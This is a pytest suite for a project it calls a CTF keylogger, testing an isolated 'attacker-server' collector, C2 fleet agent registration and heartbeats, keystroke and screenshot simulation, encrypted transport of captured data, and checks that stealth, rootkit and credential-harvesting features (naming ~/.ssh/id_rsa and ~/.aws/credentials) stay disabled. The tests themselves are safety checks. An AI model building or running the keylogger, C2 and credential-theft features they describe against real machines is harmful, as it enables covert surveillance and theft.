"""
Safe Environment Testing Suite for CTF KeyLogger
Tests all components in isolation without affecting host system
"""

import os
import subprocess
import time
import uuid
from pathlib import Path

import pytest
import requests


def _docker_safe_tests_enabled():
    return os.environ.get("SAFE_TEST_DOCKER") == "1"


docker_only = pytest.mark.skipif(
    not _docker_safe_tests_enabled(),
    reason=(
        "requires isolated Docker test environment; "
        "set SAFE_TEST_DOCKER=1 inside docker-compose.test.yml"
    ),
)

COLLECTOR_AUTH_HEADERS = {
    "Authorization": "Bearer test-auth-token-for-ctf-development-only",
}


@docker_only
class TestSafeEnvironment:
    """Verify the testing environment is properly isolated"""

    def test_no_internet_access(self):
        """Ensure containers cannot reach external internet"""
        with pytest.raises(requests.exceptions.ConnectionError):
            requests.get("https://www.google.com", timeout=5)

    def test_server_reachable(self):
        """Verify attacker server is reachable within isolated network"""
        response = requests.get(
            "http://attacker-server:8000/health",
            headers=COLLECTOR_AUTH_HEADERS,
            timeout=5,
        )
        assert response.status_code == 200

    def test_dashboard_reachable(self):
        """Verify dashboard is reachable"""
        response = requests.get("http://attacker-server:8080", timeout=5)
        assert response.status_code in [200, 302, 401]  # May redirect to login


@docker_only
class TestSimulatorUtilities:
    """Verify simulator utilities run only inside the isolated test display."""

    def test_keyboard_simulation_tool(self):
        """Verify xdotool can type into the simulator's own Xvfb display."""
        result = subprocess.run(["xdotool", "type", "test_string"], check=False)
        time.sleep(1)
        assert result.returncode == 0

    def test_screenshot_capture(self):
        """Test screenshot capture in virtual display"""
        # Screenshot should capture Xvfb display, not host
        subprocess.run(["scrot", "/tmp/test_screenshot.png"], check=False)
        assert Path("/tmp/test_screenshot.png").exists()


@docker_only
class TestTransport:
    """Test data transport in isolated network"""

    def test_e2e_collector_health(self):
        """Test HTTP reachability of the E2E collector."""
        response = requests.get(
            "http://attacker-server:8000/health",
            headers=COLLECTOR_AUTH_HEADERS,
            timeout=5,
        )
        assert response.status_code == 200

    def test_websocket_requires_authentication(self):
        """Test dashboard WebSocket rejects unauthenticated clients."""
        import asyncio

        import websockets
        from websockets.exceptions import ConnectionClosed

        async def test_ws():
            uri = "ws://attacker-server:8080/ws/dashboard"
            with pytest.raises(ConnectionClosed):
                async with websockets.connect(uri) as websocket:
                    await asyncio.wait_for(websocket.recv(), timeout=5)

        asyncio.run(test_ws())


class TestEncryption:
    """Test encryption in isolated environment"""

    def test_e2e_encryption(self, tmp_path):
        """Test E2E encryption/decryption"""
        import base64

        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import x25519

        from crypto.envelope import Envelope, HybridEnvelope
        from crypto.protocol import E2EProtocol

        server_private = x25519.X25519PrivateKey.generate()
        server_public = server_private.public_key()
        server_public_bytes = server_public.public_bytes(
            encoding=serialization.Encoding.Raw,
            format=serialization.PublicFormat.Raw,
        )

        test_message = b"test_sensitive_data"
        protocol = E2EProtocol(
            {
                "server_public_key": base64.b64encode(server_public_bytes).decode("utf-8"),
                "key_store_path": str(tmp_path),
                "pin_server_key": True,
            }
        )
        encrypted = protocol.encrypt(test_message)
        decrypted = HybridEnvelope.decrypt(Envelope.from_bytes(encrypted), server_private)

        assert decrypted == test_message
        assert encrypted != test_message


@docker_only
class TestFleetManagement:
    """Test C2 capabilities in safe environment"""

    def test_agent_registration(self):
        """Test agent registration with fleet controller"""
        response = requests.post(
            "http://attacker-server:8080/api/v1/fleet/register",
            json={
                "agent_id": f"test-agent-{uuid.uuid4().hex}",
                "hostname": "test-victim",
                "platform": "linux",
                "version": "1.0.0",
                "public_key": "test-key",
                "capabilities": {},
                "metadata": {},
            },
            timeout=10,
        )
        assert response.status_code in [200, 201]

    def test_heartbeat(self):
        """Test heartbeat mechanism"""
        registration = requests.post(
            "http://attacker-server:8080/api/v1/fleet/register",
            json={
                "agent_id": f"test-agent-heartbeat-{uuid.uuid4().hex}",
                "hostname": "test-victim",
                "platform": "linux",
                "version": "1.0.0",
                "public_key": "test-key",
                "capabilities": {},
                "metadata": {},
            },
            timeout=10,
        )
        assert registration.status_code in [200, 201]
        token = registration.json()["access_token"]

        response = requests.post(
            "http://attacker-server:8080/api/v1/fleet/heartbeat",
            json={"status": "ONLINE", "uptime": 1.0, "metrics": {}},
            headers={"Authorization": f"Bearer {token}"},
            timeout=10,
        )
        assert response.status_code == 200


class TestStealth:
    """Test stealth capabilities (when enabled)"""

    def test_process_masking(self):
        """Test process name masking"""
        import psutil

        current_process = psutil.Process()

        # In testing, stealth should be disabled
        # This test verifies it's NOT masquerading
        assert "python" in current_process.name().lower()

    def test_no_rootkit_in_test(self):
        """Ensure rootkit is NOT loaded in test environment"""
        from config.settings import Settings

        assert not Settings().get("rootkit.enabled", False)


class TestDataPrivacy:
    """Ensure sensitive data stays in isolated environment"""

    @docker_only
    def test_no_real_credentials(self):
        """Verify no real credentials are harvested"""
        # In test env, credential harvesting should be disabled
        # Check that real credential paths don't exist
        assert not Path.home().joinpath(".ssh/id_rsa").exists()
        assert not Path.home().joinpath(".aws/credentials").exists()

    @docker_only
    def test_data_stays_local(self):
        """Verify captured data doesn't leave container"""
        with pytest.raises(requests.exceptions.ConnectionError):
            requests.post("https://example.com/ingest", timeout=5)


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])
